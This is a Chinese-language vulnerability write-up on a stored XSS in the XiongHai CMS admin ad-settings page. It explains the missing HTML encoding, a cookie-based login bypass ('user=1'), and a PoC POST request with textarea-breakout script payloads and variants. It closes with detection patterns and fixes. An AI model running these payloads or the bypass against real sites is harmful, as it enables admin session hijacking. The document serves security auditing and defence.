---
id: web-generic-xss-xhcms-adset-ad1-textarea-breakout
title: 熊海CMS 后台 adset.php 广告内容回显在 textarea 中未编码：</textarea><script> 闭合标签形成存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: textarea-breakout-stored-xss-admin
aliases:
- 熊海CMS 存储型XSS
- adset 广告XSS
- textarea 闭合XSS
- xhcms 后台XSS
- 广告设置 XSS
tags:
- xss
- php
- stored
- textarea-breakout
- cms
- source-audit
- xhcms
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:20:33+08:00'
  notes: 已对照原文与本地图片核对：adset.php ad1 经 addslashes 入库、textarea 原样 echo、</textarea><script> payload；保存成功截图来自原文外链图；同文件 SQL 注入按原文判定误报；未执行命令。dedup 推荐 new。
---

## 一句话结论

熊海CMS 后台广告设置 `admin/files/adset.php` 把数据库中的 `ad1` 直接输出在 `<textarea ...><?php echo $ad['ad1']?></textarea>` 内，提交 `</textarea><script>alert(1)</script>` 即可闭合文本域写入脚本；`addslashes` 只转义引号，对不需要引号的 HTML 标签 payload 无效，形成后台存储型 XSS。

## 原理

- 源码（adset.php）：`$ad1=addslashes($_POST['ad1']); if ($save==1){ $query="UPDATE adword SET ad1='$ad1', ..."; @mysql_query($query) or die(...); }`，保存后模板 `<?php echo $ad['ad1']?>` 原样输出在 `<textarea name="ad1" ...>` 中。
- 输出上下文是 textarea 的文本节点，唯一需要的「逃逸字符」是 `</textarea>`：`</textarea><script>alert(1)</script>` 会结束文本域，后面的 `<script>` 作为正常 HTML 执行。
- 过滤错配：`addslashes` 只处理 `'`、`"`、`\`、NUL，payload 中没有这些字符也能成立；即使有，HTML 解析器也不识别反斜杠转义，SQL 转义与 HTML 编码是两套规则。
- 触发位置：广告设置页面本身（管理员打开 `?r=adset` 时执行）；广告内容通常也会在前台广告位输出，若前台同样不编码，可扩展到前台存储型 XSS（需另行验证输出点）。
- 同类文件 `admin/login` 的参数也被证明可经 SQL 报错页反射 XSS；该 CMS 后台多处输出缺少 HTML 编码。

## 触发条件

- 攻击者能进入后台广告设置页（熊海CMS `checklogin.php` 只校验 `$_COOKIE['user']` 非空，`Cookie: user=1` 即可绕过；或已拿到管理员会话）。
- `save=1` 提交后广告内容写入 `adword` 表，管理员/攻击者再次打开广告设置页时触发。
- 后台页面无 CSP 或允许内联脚本。

## 利用步骤

1. 访问 `admin/?r=adset`（带 `Cookie: user=1` 绕过登录，或正常登录后台）。
2. 提交表单：`ad1=</textarea><script>alert(1)</script>&save=1`（其余 ad2/ad3 可留空）。
3. 返回「广告设置成功更新」后刷新广告设置页，脚本在 textarea 之后执行，弹窗验证。
4. 将 `alert(1)` 换成读取/外带 Cookie 或调用后台接口的脚本，即可在管理员会话中持久化执行。

## PoC

```http
POST /admin/?r=adset HTTP/1.1
Host: target
Cookie: user=1
Content-Type: application/x-www-form-urlencoded

ad1=%3C%2Ftextarea%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E&save=1
```

```text
# 页面源码（节选）
<textarea name="ad1" class="form-control col-lg-12" placeholder="ad-1"></textarea><script>alert(1)</script></textarea>
```

## 变体与关联

- 变体：若模板对 `<script>` 二次过滤，可用事件型标签（`</textarea><img src=1 onerror=alert(1)>`）或 `<svg onload=...>`。
- 变体：同一 `adset.php` 的 SQL 注入是误报（`addslashes` + 单引号包裹），但 XSS 成立；审计时要区分「SQL 上下文过滤」与「HTML 上下文输出」。
- 关联：[[web-generic-xss-sql-error-message-query-reflection]] 是同一 CMS 登录页经 SQL 报错回显的反射型 XSS；[[web-generic-xss-bluecms-news-content-filter-data-blacklist-bypass]] 是另一 CMS 的后台存储型 XSS。
- 边界：输出改为 `htmlspecialchars($ad['ad1'])`、CSP 禁止内联脚本、后台鉴权修复后失效。

## 检测与防御

- 检测：`adword`/广告内容字段出现 `</textarea>`、`<script`、`onerror=`、`onload=`；`adset` 保存请求的 `ad1` 含 HTML 标签。
- 修复：所有数据库内容输出到 HTML 时按上下文编码（textarea 内同样需要 `htmlspecialchars`）；富文本使用白名单清洗。
- 加固：后台鉴权改为服务端会话校验（不能只看 cookie 非空）；Cookie 设置 `HttpOnly`；部署 CSP；后台操作加 CSRF token。
